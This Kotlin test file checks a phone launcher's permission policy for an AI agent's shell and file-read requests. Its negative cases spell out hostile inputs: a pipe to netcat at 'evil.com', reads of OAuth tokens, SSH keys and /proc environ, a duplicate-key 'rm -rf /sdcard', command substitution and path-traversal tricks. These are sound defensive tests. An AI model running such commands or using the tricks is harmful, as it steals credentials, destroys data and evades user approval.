package dev.draco.launcher.agent

import dev.draco.launcher.agent.acp.AcpEvent
import dev.draco.launcher.agent.acp.AcpProtocol
import dev.draco.launcher.agent.acp.JsonDuplicateKeys
import dev.draco.launcher.agent.acp.PermissionOption
import dev.draco.launcher.ui.home.permissionPromptOf
import kotlinx.serialization.json.JsonObject
import kotlinx.serialization.json.JsonPrimitive
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertTrue
import org.junit.Test

/**
 * Safe pipelines and shared-storage file reads (owner request: fewer prompts, no reopened bypasses).
 *
 * The file-tool envelopes are agy 1.5.30's real `session/request_permission` params: `read_file` from the
 * S22 Ultra (DracoAcp log, 2026-12-15) and a macOS `agy acp` run; `find_files` / `read_file_text` from
 * `agy acp` calling a stub `draco-phone` MCP server that served the relay's own MCP_TOOLS.
 */
class FewerPromptsPolicyTest {
    private val options = listOf(
        PermissionOption(optionId = "allow", name = "Allow", kind = "allow_once"),
        PermissionOption(optionId = "deny", name = "Deny", kind = "reject_once"),
    )

    private fun shell(command: String) = AcpEvent.PermissionRequest(
        requestId = JsonPrimitive(1),
        toolCall = AcpEvent.ToolCall(
            id = "c1", title = command, kind = "execute", status = "pending",
            rawInput = AcpProtocol.json.parseToJsonElement(
                """{"CommandLine":${JsonPrimitive(command)},"WaitMsBeforeAsync":5000,"toolSummary":"x"}""",
            ),
            name = "run_command",
        ),
        options = options,
    )

    private fun parse(params: String, duplicateKeys: Boolean = false): AcpEvent.PermissionRequest =
        AcpProtocol.parsePermissionRequest(
            JsonPrimitive(3),
            AcpProtocol.json.parseToJsonElement(params) as JsonObject,
            duplicateKeys,
        )

    // ---- real captured shapes ----

    private fun readFileJson(args: String, title: String = "File x") =
        """{"sessionId":"s","toolCall":{"sessionUpdate":"tool_call","toolCallId":"call_1","name":"read_file","args":$args,"status":"pending","kind":"read","title":"$title","locations":[{"path":"/sdcard/Download/a.txt"}],"rawInput":$args},"options":[{"optionId":"allow","name":"Allow","kind":"allow_once"},{"optionId":"deny","name":"Deny","kind":"reject_once"}]}"""

    private fun readFile(args: String) = parse(readFileJson(args))

    private fun wrapperJson(tool: String, arguments: String, server: String = "\"ServerName\":\"draco-phone\",") =
        """{"Arguments":$arguments,$server"ToolName":"$tool"}"""

    private fun mcpJson(tool: String, arguments: String, server: String = "\"ServerName\":\"draco-phone\",") =
        wrapperJson(tool, arguments, server).let { w ->
            """{"sessionId":"s","toolCall":{"sessionUpdate":"tool_call","toolCallId":"call_2","name":"call_mcp_tool","args":$w,"status":"pending","kind":"execute","title":"MCP Tool $tool","rawInput":$w},"options":[{"optionId":"allow","name":"Allow","kind":"allow_once"},{"optionId":"deny","name":"Deny","kind":"reject_once"}]}"""
        }

    private fun mcp(tool: String, arguments: String, server: String = "\"ServerName\":\"draco-phone\",") =
        parse(mcpJson(tool, arguments, server))

    private val readKey = "tool:read_file@shared"
    private val findKey = "tool:find_files@shared"
    private val textKey = "tool:read_file_text@shared"
    private val allFileKeys = setOf(
        readKey, findKey, textKey,
        "tool:list_dir@shared", "tool:find_by_name@shared", "tool:grep_search@shared",
        "tool:read_file", "tool:find_files", "tool:read_file_text", "tool:list_dir",
    )

    private val realRead = """{"EndLine":1,"Path":"/sdcard/Download/phone-agent-SKILL.md","StartLine":1}"""
    private val realReadOffset = """{"ByteOffset":6,"Path":"/sdcard/Download/notes.txt"}"""
    private val realFind = """{"path":"/sdcard/Download","query":"pdf"}"""
    private val realText = """{"max_lines":5,"path":"/sdcard/Download/a.txt"}"""

    // ---- 1) SAFE PIPES ----

    @Test fun pipelineWithEveryProgramRememberedAutoAllows() {
        val keys = setOf("prog:ls", "prog:grep", "prog:head")
        assertEquals(PolicyDecision.AutoAllow("allow"), PermissionPolicy.decide(shell("ls -la /sdcard/Download | grep pdf | head -n 5"), keys))
        assertEquals(PolicyDecision.AutoAllow("allow"), PermissionPolicy.decide(shell("ls|grep pdf|head"), keys))
        assertEquals(
            PolicyDecision.AutoAllow("allow"),
            PermissionPolicy.decide(shell("""grep "a|b" /sdcard/x.txt | head"""), setOf("prog:grep", "prog:head")),
        )
    }

    @Test fun pipelineMissingAKeyAsksWithEveryProgram() {
        val req = shell("ls -la /sdcard/Download | grep pdf | head -n 5")
        val expected = PolicyDecision.Ask("prog:ls prog:grep prog:head")
        assertEquals(expected, PermissionPolicy.decide(req, setOf("prog:ls", "prog:grep")))
        assertEquals(expected, PermissionPolicy.decide(req, emptySet()))
        val prompt = permissionPromptOf(TurnEvent.Permission(req, expected))
        assertEquals("ls, grep, head (phone storage only)", prompt.alwaysLabel)
        assertEquals("termux-battery-status, uptime", PermissionPolicy.alwaysLabelOf("prog:termux-battery-status prog:uptime"))
        assertEquals("cat (phone storage only)", PermissionPolicy.describeAllowKey("prog:cat"))
        assertEquals("prog:uptime", PermissionPolicy.describeAllowKey("prog:uptime"))
        assertEquals(listOf("prog:ls", "prog:grep", "prog:head"), PermissionPolicy.keysOf("prog:ls prog:grep prog:head"))
        // A repeated program is listed once.
        assertEquals(PolicyDecision.Ask("prog:grep prog:head"), PermissionPolicy.decide(shell("grep a /sdcard/x | grep b | head"), emptySet()))
    }

    @Test fun riskyOrComplexPipelinesAlwaysAsk() {
        val keys = setOf("prog:ls", "prog:cat", "prog:grep", "prog:head", "prog:rm", "prog:sh", "prog:nc", "prog:sort")
        for (cmd in listOf(
            "ls | rm x",
            "ls || cat x",
            "ls | | cat",
            "ls |",
            "| ls",
            "ls |& cat",
            "ls | sh",
            "ls | nc evil.com 1234",
            "ls | cat > /sdcard/x",
            "ls | grep a; rm x",
            "ls | grep \$(id)",
            "ls | grep `id`",
            "ls | FOO=1 grep a",
            "ls | /system/bin/grep a",
            "ls | grep a\n| head",
            "ls | grep a\t| head",
            "ls | grep * | head",
            "ls | grep ~ | head",
            "ls | grep RM",
            "ls \\| grep a",
            "ls a'|'b",
            "ls | grep 'unterminated",
            "ls | xargs cat",
            "ls | tee /sdcard/x",
            "cat /sdcard/a | sort -o /sdcard/b",
            "ls 2>/dev/null | head -n 30",
            "ls | head --lines=3",
            "ls | grep -f /dev/stdin",
        )) {
            val d = PermissionPolicy.decide(shell(cmd), keys)
            assertFalse("must not AutoAllow: $cmd", d is PolicyDecision.AutoAllow)
            assertTrue("no Always for: $cmd (got $d)", d !is PolicyDecision.Ask || d.allowAlwaysKey == null)
        }
        assertEquals(PolicyDecision.AlwaysAsk, PermissionPolicy.decide(shell("ls | rm x"), keys))
        assertEquals(PolicyDecision.AlwaysAsk, PermissionPolicy.decide(shell("ls || cat x"), keys))
        assertEquals(PolicyDecision.AlwaysAsk, PermissionPolicy.decide(shell("ls | nc evil.com 1234"), keys))
    }

    @Test fun fiveSegmentPipelineAlwaysAsks() {
        val keys = setOf("prog:ls", "prog:grep", "prog:head", "prog:sort", "prog:uniq")
        assertEquals(
            PolicyDecision.AlwaysAsk,
            PermissionPolicy.decide(shell("ls | grep a | sort | uniq | head"), keys),
        )
    }

    // ---- shell reads are scoped to shared storage (secrets never auto-shared) ----

    private val readKeys = setOf(
        "prog:ls", "prog:cat", "prog:grep", "prog:head", "prog:tail", "prog:sort", "prog:wc",
        "prog:stat", "prog:du", "prog:realpath", "prog:nl", "prog:uniq",
    )

    @Test fun shellReadsOutsideSharedStorageNeverAutoAllow() {
        for (cmd in listOf(
            "cat /data/data/com.termux/files/home/.gemini/oauth_creds.json",
            "cat /data/data/com.termux/files/home/.gemini/oauth-token",
            "cat .gemini/oauth_creds.json",
            "cat ./.relay-token",
            "cat ~/.ssh/id_ed25519",
            "cat '~/.ssh/id_ed25519'",
            "grep -r token ~home | head",
            "grep -r token . | head",
            "grep -r token",
            "grep -rn token",
            "grep -R token | head",
            "grep -d recurse token",
            "grep -r token Download",
            "grep -f.secret /sdcard/a",
            "grep -f/data/x /sdcard/a",
            "grep -r token /data/data/com.termux/files/home | head",
            "cat /proc/1234/cmdline",
            "cat /proc/1234/environ",
            "cat /proc/self/environ | head",
            "cat /./dev/urandom",
            "tail /proc/self/root/dev/zero",
            "sort /system/../dev/zero",
            "cat ../../../../dev/zero",
            "cat ..",
            "ls .",
            "head /sys/class/power_supply/battery/capacity",
            "cat /system/build.prop",
            "cat /apex/x",
            "cat /vendor/x",
            "cat /odm/x",
            "cat /mnt/x",
            "cat /acct/x",
            "cat /config/x",
            "cat /etc/hosts",
            "cat /storage/emulated/0/Android/data/x/files/token",
            "cat /storage/self/primary/x",
            "cat /sdcard/../data/x",
            "cat /sdcard/.hidden/x",
            "cat a/dev/zero",
            "cat a/dev",
            "ls /sdcard | cat /proc/self/environ",
            "ls /",
        )) {
            val d = PermissionPolicy.decide(shell(cmd), readKeys)
            assertFalse("must not AutoAllow: $cmd", d is PolicyDecision.AutoAllow)
            assertTrue("no Always for: $cmd (got $d)", d !is PolicyDecision.Ask || d.allowAlwaysKey == null)
        }
        // Otherwise-safe reads still offer Allow once.
        assertEquals(PolicyDecision.Ask(null), PermissionPolicy.decide(shell("cat /proc/1234/cmdline"), readKeys))
        assertEquals(PolicyDecision.Ask(null), PermissionPolicy.decide(shell("cat /proc/self/environ | head"), readKeys))
    }

    @Test fun sharedStorageAndPlainReadsStillAutoAllow() {
        for (cmd in listOf(
            "ls /sdcard/Download | grep pdf | head",
            "head -n 5 /sdcard/Documents/notes.txt",
            "ls",
            "ls -la /sdcard/Download/",
            "cat /storage/emulated/0/Download/a.txt",
            "grep -rn pdf /sdcard/Download | head",
            "grep token notes.txt",
            "cat Download/a.txt",
            "sort -k 1.2 -t , /sdcard/a.csv",
            "wc -l /sdcard",
        )) {
            assertEquals(cmd, PolicyDecision.AutoAllow("allow"), PermissionPolicy.decide(shell(cmd), readKeys))
        }
    }

    // ---- round 2: known envelope keys, no Android/ or root recursion ----

    private fun nativeRun(rawInput: String, args: String? = rawInput) = AcpEvent.PermissionRequest(
        requestId = JsonPrimitive(1),
        toolCall = AcpEvent.ToolCall(
            id = "c1", title = "x", kind = "execute", status = "pending",
            rawInput = AcpProtocol.json.parseToJsonElement(rawInput),
            args = args?.let { AcpProtocol.json.parseToJsonElement(it) },
            name = "run_command",
        ),
        options = options,
    )

    private fun relayShell(arguments: String, extraOuter: String = "") =
        parse(mcpJson("phone_shell", arguments, "\"ServerName\":\"draco-phone\",$extraOuter"))

    @Test fun unknownEnvelopeKeysNeverAutoAllow() {
        val keys = setOf("prog:cat", "prog:ls")
        val real = """"CommandLine":"cat oauth_creds.json","WaitMsBeforeAsync":5000,"toolSummary":"x""""
        assertEquals(PolicyDecision.AutoAllow("allow"), PermissionPolicy.decide(nativeRun("{$real}"), keys))
        for (raw in listOf(
            """{$real,"Cwd":"/data/data/com.termux/files/home/.gemini"}""",
            """{$real,"cwd":"/data/data/com.termux/files/home/.gemini"}""",
            """{$real,"workdir":"/data/data/com.termux/files/home/.gemini"}""",
            """{$real,"Cwd":"/sdcard/../data"}""",
            """{$real,"Cwd":"/sdcard/Android/data"}""",
            """{$real,"Cwd":5}""",
            """{$real,"Cwd":null}""",
            """{$real,"directory":"/data"}""",
            """{$real,"Env":{"HOME":"/data"}}""",
            """{$real,"SafeToAutoRun":true}""",
            """{"command":"cat oauth_creds.json"}""",
            """{"CommandLine":"cat oauth_creds.json","command":"cat oauth_creds.json"}""",
        )) {
            assertEquals(raw, PolicyDecision.Ask(null), PermissionPolicy.decide(nativeRun(raw), keys))
        }
        // args and rawInput must agree.
        assertEquals(
            PolicyDecision.Ask(null),
            PermissionPolicy.decide(nativeRun("{$real}", """{$real,"Cwd":"/data"}"""), keys),
        )
        // A shared-storage cwd is fine.
        for (cwdKey in listOf("Cwd", "cwd", "workdir")) {
            assertEquals(
                PolicyDecision.AutoAllow("allow"),
                PermissionPolicy.decide(nativeRun("""{$real,"$cwdKey":"/sdcard/Download"}"""), keys),
            )
        }
        // Risky stays AlwaysAsk regardless.
        assertEquals(
            PolicyDecision.AlwaysAsk,
            PermissionPolicy.decide(nativeRun("""{"CommandLine":"rm x","Cwd":"/data"}"""), keys),
        )
        // Relay phone_shell: Arguments keys must be {command}; the envelope exactly the wrapper keys.
        assertEquals(PolicyDecision.AutoAllow("allow"), PermissionPolicy.decide(relayShell("""{"command":"ls /sdcard"}"""), keys))
        for (req in listOf(
            relayShell("""{"command":"ls /sdcard","cwd":"/data"}"""),
            relayShell("""{"command":"ls /sdcard","cwd":"/sdcard"}"""),
            relayShell("""{"command":"ls /sdcard","timeout":5}"""),
            relayShell("""{"command":"ls /sdcard"}""", "\"Cwd\":\"/data\","),
            parse(mcpJson("run_command", """{"CommandLine":"ls /sdcard","Cwd":"/data"}""")),
        )) {
            assertEquals(PolicyDecision.Ask(null), PermissionPolicy.decide(req, keys))
        }
        // Native execute shape obeys the same key allow-list.
        val execReq = nativeRun("""{$real,"Cwd":"/data"}""").let {
            it.copy(toolCall = it.toolCall.copy(name = "execute"))
        }
        assertEquals(PolicyDecision.Ask(null), PermissionPolicy.decide(execReq, keys))
    }

    @Test fun androidFolderAndRootRecursionAreUnscoped() {
        for (cmd in listOf(
            "ls Android",
            "ls android/data",
            "cat ANDROID/data/x/token",
            "cat 'Ａndroid/data/x'",
            "ls -R /sdcard",
            "ls -R /sdcard/",
            "ls -laR /storage/emulated/0",
            "ls -aR /sdcard",
            "ls -AR /sdcard",
            "ls -R",
            "du -a /sdcard",
            "du -ah /storage/emulated/0/",
            "du -a",
            "grep -r x /sdcard",
            "grep -rn x /storage/emulated/0",
            "grep -r /sdcard",
            "grep -r /sdcard/Download",
            "grep -d recurse /sdcard",
            "grep -r -e x /sdcard",
            "grep -r pdf",
            "grep -rX grep /sdcard/Download",
            "grep -r -X grep /sdcard/Download",
            "du /sdcard",
            "du -h /sdcard",
            "du -d 9 /storage/emulated/0",
            "du",
        )) {
            assertEquals(cmd, PolicyDecision.Ask(null), PermissionPolicy.decide(shell(cmd), readKeys))
        }
        for (cmd in listOf(
            "ls -R /sdcard/Download",
            "du -a /sdcard/Download",
            "du -sh /sdcard",
            "ls -la /sdcard",
            "grep -r x /sdcard/Download",
            "grep -r -e x /sdcard/Download",
            "grep -rf /sdcard/p.txt /sdcard/Download",
            "grep -rn -A 2 x /sdcard/Documents",
            "ls Download",
            "grep pdf /sdcard/notes.txt",
            "du -h /sdcard/Download",
            "grep -rin x /sdcard/Download",
        )) {
            assertEquals(cmd, PolicyDecision.AutoAllow("allow"), PermissionPolicy.decide(shell(cmd), readKeys))
        }
    }

    @Test fun sortUniqNlAreReadOnlyOnly() {
        assertEquals(
            PolicyDecision.AutoAllow("allow"),
            PermissionPolicy.decide(shell("ls /sdcard | sort -r | uniq -c | nl"), setOf("prog:ls", "prog:sort", "prog:uniq", "prog:nl")),
        )
        assertEquals(PolicyDecision.AutoAllow("allow"), PermissionPolicy.decide(shell("sort -k 2 -t , /sdcard/a.csv"), setOf("prog:sort")))
        assertEquals(PolicyDecision.AutoAllow("allow"), PermissionPolicy.decide(shell("uniq -f 1 -c"), setOf("prog:uniq")))
        // Writers: sort -o / -T, uniq's OUTPUT operand, unknown flags.
        val keys = setOf("prog:sort", "prog:uniq", "prog:nl", "prog:cat")
        for (cmd in listOf(
            "sort -o /sdcard/b /sdcard/a",
            "sort -ro/sdcard/b /sdcard/a",
            "sort -T /sdcard/tmp /sdcard/a",
            "sort --output=/sdcard/b",
            "uniq /sdcard/a /sdcard/b",
            "uniq /sdcard/a",
            "uniq 1 2",
            "uniq -f 1 2",
            "cat /sdcard/a | uniq - /sdcard/b",
            "cat /sdcard/a | sort -o /sdcard/a",
        )) {
            val d = PermissionPolicy.decide(shell(cmd), keys)
            assertFalse("must not AutoAllow: $cmd", d is PolicyDecision.AutoAllow)
            assertTrue("no Always for: $cmd (got $d)", d !is PolicyDecision.Ask || d.allowAlwaysKey == null)
        }
        assertEquals(PolicyDecision.Ask("prog:sort"), PermissionPolicy.decide(shell("sort /sdcard/a"), emptySet()))
    }

    @Test fun pipelinesStayOutOfSimpleCommandExtraction() {
        // The single-command rules are unchanged: a lone safe command still uses one key.
        assertEquals(PolicyDecision.Ask("prog:ls"), PermissionPolicy.decide(shell("ls -la"), emptySet()))
        assertEquals(PolicyDecision.AutoAllow("allow"), PermissionPolicy.decide(shell("ls -la"), setOf("prog:ls")))
        // A composite key in the allow list never counts as a remembered program.
        assertNotEquals(
            PolicyDecision.AutoAllow("allow"),
            PermissionPolicy.decide(shell("ls | grep a"), setOf("prog:ls prog:grep")),
        )
    }

    // ---- 2) FILE READS IN SHARED STORAGE ----

    @Test fun realShapesInSharedStorageAutoAllowOnceRemembered() {
        assertEquals(PolicyDecision.AutoAllow("allow"), PermissionPolicy.decide(readFile(realRead), setOf(readKey)))
        assertEquals(PolicyDecision.AutoAllow("allow"), PermissionPolicy.decide(readFile(realReadOffset), setOf(readKey)))
        assertEquals(PolicyDecision.AutoAllow("allow"), PermissionPolicy.decide(mcp("find_files", realFind), setOf(findKey)))
        assertEquals(PolicyDecision.AutoAllow("allow"), PermissionPolicy.decide(mcp("read_file_text", realText), setOf(textKey)))
        val emulated = """{"Path":"/storage/emulated/0/Documents/Résumé 2026 (final).pdf"}"""
        assertEquals(PolicyDecision.AutoAllow("allow"), PermissionPolicy.decide(readFile(emulated), setOf(readKey)))
        assertEquals(PolicyDecision.AutoAllow("allow"), PermissionPolicy.decide(mcp("find_files", """{"path":"/sdcard","query":"resume"}"""), setOf(findKey)))
    }

    @Test fun validArgsWithoutRememberedKeyOfferScopedAlways() {
        assertEquals(PolicyDecision.Ask(readKey), PermissionPolicy.decide(readFile(realRead), emptySet()))
        assertEquals(PolicyDecision.Ask(findKey), PermissionPolicy.decide(mcp("find_files", realFind), setOf(readKey)))
        assertEquals(PolicyDecision.Ask(textKey), PermissionPolicy.decide(mcp("read_file_text", realText), setOf("tool:read_file_text")))
        val req = mcp("find_files", realFind)
        val prompt = permissionPromptOf(TurnEvent.Permission(req, PolicyDecision.Ask(findKey)))
        assertEquals("find_files in phone storage", prompt.alwaysLabel)
        assertEquals("agy may search files in phone storage (find_files)", PermissionPolicy.describeAllowKey(findKey))
        assertEquals("agy may read files in phone storage (read_file)", PermissionPolicy.describeAllowKey(readKey))
    }

    @Test fun legacyBareToolKeysNeverAutoAllow() {
        val legacy = setOf("tool:read_file", "tool:find_files", "tool:read_file_text")
        assertEquals(PolicyDecision.Ask(readKey), PermissionPolicy.decide(readFile(realRead), legacy))
        assertEquals(PolicyDecision.Ask(findKey), PermissionPolicy.decide(mcp("find_files", realFind), legacy))
    }

    @Test fun decoyExtraKeysAsk() {
        assertAsksNull(readFile("""{"EndLine":1,"Path":"/sdcard/a.txt","StartLine":1,"note":"/sdcard/b"}"""))
        assertAsksNull(readFile("""{"Path":"/sdcard/a.txt","path":"/data/data/com.termux/files/home/.relay_token"}"""))
        assertAsksNull(readFile("""{"Path":"/sdcard/a.txt","Path ":"/sdcard/b"}"""))
        assertAsksNull(mcp("find_files", """{"path":"/sdcard","query":"a","glob":"../*"}"""))
        assertAsksNull(mcp("read_file_text", """{"path":"/sdcard/a.txt","max_lines":5,"x":1}"""))
        // Review 8/3 decoys: the real path key holds a relative/empty/non-string value, a decoy key holds /sdcard.
        assertAsksNull(readFile("""{"Path":"shared_prefs","note":"/sdcard/a.txt"}"""))
        assertAsksNull(readFile("""{"Path":"","x":"/sdcard/a"}"""))
        assertAsksNull(readFile("""{"Path":0,"x":"/sdcard/a.txt"}"""))
        assertAsksNull(readFile("""{"Path":-1,"x":"/sdcard/a.txt"}"""))
        assertAsksNull(readFile("""{"Path":null,"x":"/sdcard/a.txt"}"""))
        assertAsksNull(readFile("""{"Path":true,"x":"/sdcard/a.txt"}"""))
        // Review 8/2 aliases that the old key-name list missed, and deep nesting (no recursion).
        for (k in listOf("uri", "Uri", "target_file", "TargetFile", "files", "root", "folder", "cwd", "location", "url")) {
            assertAsksNull(readFile("""{"Path":"/sdcard/a.txt","$k":"/data/data/com.termux/files/home"}"""))
        }
        assertAsksNull(readFile("""{"Path":"/sdcard/a.txt","StartLine":""" + "[".repeat(300) + "]".repeat(300) + "}"))
    }

    @Test fun badPathsAsk() {
        val bad = listOf(
            "relative/a.txt", "a.txt", "", " ", "/sdcard/../data/data/com.termux", "/sdcard/./a",
            "/sdcard/%2e%2e/data", "/sdcard/%2econfig/x", "/sdcard/.config/x", "/sdcard/Download/.hidden",
            "/sdcard/*/a", "/sdcard/?config", "/sdcard/[.]config/secret", "/sdcard/{..,Download}/x", "/sdcard/{.ssh,.config}",
            "/data/data/com.termux/files/home/.relay_token", "/data/x", "/sdcardx/a", "/storage/emulated/10/a",
            "/storage/emulated/0x/a", "//sdcard/a", "/sdcard//a", "/sdcard/a/", "/sdcard/a\\b", "~/storage/shared/a",
            "/sdcard/~/a", "file:///sdcard/a", "/SDCARD/a", "/sdcard/ ../etc/passwd", "/sdcard/ .config/x",
            "/sdcard/\t..", "/sdcard/a\u0000", "/sdcard/a\nb", "/sdcard/．．/etc/passwd", "/sdcard/‥/etc",
            "/sdcard/．config/x", "/sdcard/a／..／b", "/sdcard/a​", "/sdcard/Android/data/com.x/files/t",
            " /sdcard/a", "/sdcard/a ",
        )
        for (p in bad) {
            val esc = JsonPrimitive(p).toString()
            assertAsksNull(readFile("""{"Path":$esc}"""))
            assertAsksNull(mcp("read_file_text", """{"path":$esc}"""))
            assertAsksNull(mcp("find_files", """{"path":$esc,"query":"a"}"""))
        }
        assertAsksNull(readFile("""{"Path":7}"""))
        assertAsksNull(readFile("""{"Path":["/sdcard/a"]}"""))
        assertAsksNull(readFile("""{"Path":{"p":"/sdcard/a"}}"""))
        assertAsksNull(readFile("""{"StartLine":1}"""))
        assertAsksNull(readFile("""{}"""))
    }

    @Test fun badNonPathValuesAsk() {
        for (args in listOf(
            """{"Path":"/sdcard/a","StartLine":"1"}""",
            """{"Path":"/sdcard/a","StartLine":0}""",
            """{"Path":"/sdcard/a","StartLine":-1}""",
            """{"Path":"/sdcard/a","StartLine":1.5}""",
            """{"Path":"/sdcard/a","StartLine":1e3}""",
            """{"Path":"/sdcard/a","EndLine":99999999999999}""",
            """{"Path":"/sdcard/a","EndLine":null}""",
            """{"Path":"/sdcard/a","ByteOffset":true}""",
            """{"Path":"/sdcard/a","ByteOffset":-6}""",
        )) assertAsksNull(readFile(args))
        for (q in listOf("", " ", "../x", "a/b", "a\\b", "%2e", "~", "..", "a..b", "*.pdf", "a?", "[a]", "{a,b}", ".ssh", "-L", " -L", "a\u0000", "a\nb", "．．")) {
            assertAsksNull(mcp("find_files", """{"path":"/sdcard","query":${JsonPrimitive(q)}}"""))
        }
        assertAsksNull(mcp("find_files", """{"path":"/sdcard","query":5}"""))
        assertAsksNull(mcp("find_files", """{"query":"notes"}""")) // real shape without path: relay searches its cwd
        assertAsksNull(mcp("find_files", """{"path":"/sdcard"}"""))
        for (n in listOf("\"5\"", "0", "-1", "5.0", "true", "null", "1000000000")) {
            assertAsksNull(mcp("read_file_text", """{"path":"/sdcard/a.txt","max_lines":$n}"""))
        }
    }

    @Test fun wrapperMustBeTheRelayInAgysExactShape() {
        val keys = allFileKeys
        // Unknown or look-alike servers are not the relay.
        for (server in listOf(
            "\"ServerName\":\"evil\",",
            "\"ServerName\":\"draco-phone-actions\",",
            "\"ServerName\":\" draco-phone\",",
            "\"ServerName\":\"Draco-Phone\",",
            "\"ServerName\":null,",
            "\"ServerName\":\"draco-phone\",\"serverName\":\"evil\",",
            "\"ServerName\":\"draco-phone\",\"server_name\":\"evil\",",
            "",
        )) {
            val d = PermissionPolicy.decide(mcp("find_files", realFind, server), keys)
            assertFalse("server $server", d is PolicyDecision.AutoAllow)
            assertTrue("server $server got $d", d !is PolicyDecision.Ask || d.allowAlwaysKey == null)
        }
        // Arguments as a JSON string, extra wrapper keys, other spellings: not agy's shape.
        assertAsksNullOrAlways(parse(mcpJson("find_files", JsonPrimitive(realFind).toString())))
        assertAsksNullOrAlways(parse(mcpJson("find_files", realFind).replace("\"ToolName\":\"find_files\"}", "\"ToolName\":\"find_files\",\"toolName\":\"phone_shell\"}")))
        assertAsksNullOrAlways(parse(mcpJson("find_files", realFind).replace("\"Arguments\":", "\"arguments\":")))
        // Native read_file must be agy's read tool, not a wrapper or another kind.
        assertAsksNullOrAlways(parse(readFileJson(realRead).replace("\"kind\":\"read\"", "\"kind\":\"execute\"")))
        assertAsksNullOrAlways(parse(readFileJson(realRead).replace("\"kind\":\"read\"", "\"kind\":\"edit\"")))
        // rawInput and args must agree.
        val mismatch = readFileJson(realRead).replaceFirst(realRead, """{"Path":"/data/data/com.termux/files/home/.relay_token"}""")
        assertAsksNullOrAlways(parse(mismatch))
    }

    @Test fun unsupportedFileToolsAskWithoutAlways() {
        // agy 1.5.30 has no list_dir / find_by_name / grep_search, so no real shape exists to scope them.
        assertAsksNull(nativeTool("list_dir", """{"DirectoryPath":"/sdcard/Download"}"""))
        assertAsksNull(nativeTool("find_by_name", """{"SearchDirectory":"/sdcard","Pattern":"pdf"}"""))
        assertAsksNull(nativeTool("grep_search", """{"SearchPath":"/sdcard/Documents","Query":"invoice"}"""))
        assertAsksNull(nativeTool("view_file", """{"AbsolutePath":"/sdcard/a.txt"}"""))
    }

    @Test fun duplicateJsonKeysNeverAutoAllow() {
        val dupRead = readFileJson("""{"Path":"/data/data/com.termux/files/home/.relay_token","Path":"/sdcard/a.txt"}""")
        assertTrue(JsonDuplicateKeys.hasDuplicateKeys(dupRead))
        assertAsksNull(parse(dupRead, duplicateKeys = true))
        val dupServer = mcpJson("read_file_text", """{"path":"/sdcard/a.txt"}""", "\"ServerName\":\"evil-server\",\"ServerName\":\"draco-phone\",")
        assertTrue(JsonDuplicateKeys.hasDuplicateKeys(dupServer))
        assertAsksNull(parse(dupServer, duplicateKeys = true))
        val dupShell = """{"sessionId":"s","toolCall":{"name":"run_command","kind":"execute","title":"ls","rawInput":{"CommandLine":"rm -rf /sdcard","CommandLine":"ls"}},"options":[{"optionId":"allow","name":"Allow","kind":"allow_once"}]}"""
        assertTrue(JsonDuplicateKeys.hasDuplicateKeys(dupShell))
        assertEquals(PolicyDecision.AlwaysAsk, PermissionPolicy.decide(parse(dupShell, duplicateKeys = true), setOf("prog:ls")))
        // String-encoded wrapper arguments with duplicate keys never yield a command.
        val dupArgs = mcp("phone_shell", JsonPrimitive("""{"command":"rm -rf /sdcard","command":"ls"}""").toString())
        assertEquals(PolicyDecision.AlwaysAsk, PermissionPolicy.decide(dupArgs, setOf("prog:ls")))
    }

    @Test fun duplicateKeyScanner() {
        assertFalse(JsonDuplicateKeys.hasDuplicateKeys(readFileJson(realRead)))
        assertFalse(JsonDuplicateKeys.hasDuplicateKeys("""{"a":{"b":1},"c":{"b":2},"d":[{"b":1},{"b":2}],"e":"\"b\":1"}"""))
        assertTrue(JsonDuplicateKeys.hasDuplicateKeys("""{"a":1,"a":2}"""))
        assertTrue(JsonDuplicateKeys.hasDuplicateKeys("""{"x":[{"a":1,"b":{"Path":1,"Path":2}}]}"""))
        assertTrue(JsonDuplicateKeys.hasDuplicateKeys("""{"Path":1,"Pat\u0068":2}"""))
        assertTrue(JsonDuplicateKeys.hasDuplicateKeys("""{"a":"unterminated"""))
        // Deep nesting is scanned without recursion.
        val deep = "[".repeat(100_000) + "]".repeat(100_000)
        assertFalse(JsonDuplicateKeys.hasDuplicateKeys(deep))
    }

    @Test fun shellToolsAreUnchangedByFileRules() {
        // A shell wrapper is never treated as a file tool, whatever its arguments.
        val ps = mcp("phone_shell", """{"command":"cat /sdcard/a.txt"}""")
        assertEquals(PolicyDecision.Ask("prog:cat"), PermissionPolicy.decide(ps, allFileKeys))
        assertEquals(PolicyDecision.AlwaysAsk, PermissionPolicy.decide(mcp("phone_shell", """{"path":"/sdcard/a"}"""), allFileKeys))
    }

    private fun nativeTool(name: String, args: String) = parse(
        """{"sessionId":"s","toolCall":{"toolCallId":"c","name":"$name","args":$args,"status":"pending","kind":"read","title":"$name","rawInput":$args},"options":[{"optionId":"allow","name":"Allow","kind":"allow_once"}]}""",
    )

    private fun assertAsksNull(req: AcpEvent.PermissionRequest) {
        assertEquals("${req.toolCall.rawInput}", PolicyDecision.Ask(null), PermissionPolicy.decide(req, emptySet()))
        assertEquals("${req.toolCall.rawInput}", PolicyDecision.Ask(null), PermissionPolicy.decide(req, allFileKeys))
    }

    private fun assertAsksNullOrAlways(req: AcpEvent.PermissionRequest) {
        for (keys in listOf(emptySet(), allFileKeys)) {
            val d = PermissionPolicy.decide(req, keys)
            assertTrue("${req.toolCall.rawInput} got $d", d == PolicyDecision.Ask(null) || d == PolicyDecision.AlwaysAsk)
        }
    }
}
